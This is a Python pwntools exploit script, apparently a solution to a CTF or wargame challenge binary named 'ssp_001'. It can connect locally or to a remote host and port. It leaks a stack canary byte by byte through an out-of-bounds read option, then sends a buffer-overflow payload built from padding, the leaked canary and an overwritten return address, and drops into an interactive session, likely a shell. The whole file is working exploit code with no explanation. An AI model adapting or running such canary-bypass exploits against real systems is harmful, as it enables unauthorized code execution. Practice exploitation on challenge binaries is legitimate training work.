from pwn import *
import sys

context(arch="i386", os="linux", log_level="info")


def start(argv=[], *a, **kw):
    if args.REMOTE:
        p = remote(sys.argv[1], int(sys.argv[2]))
        return p
    if args.LOCAL:
        p = process("./ssp_001")
        return p
    else:
        print(
            f"Usage-Remote: python ex.py REMOTE [HOST] [PORT] \nLocal: python ex.py LOCAL"
        )
        exit()


def main():
    p = start()

    canary = []

    for i in range(4):
        p.sendline(b"P")
        p.sendline(str(0x80 + i).encode())
        p.recvuntil(b"is : ")
        canary.append(int(p.recvline(), 16))

    canary = bytes(canary)
    print(canary)

    payload = b"A" * 64 + canary + b"a" * 8 + p32(0x080486B9)
    p.sendline((b"E"))
    p.sendline(str(len(payload)).encode())
    p.sendline(payload)

    p.interactive()


if __name__ == "__main__":
    main()
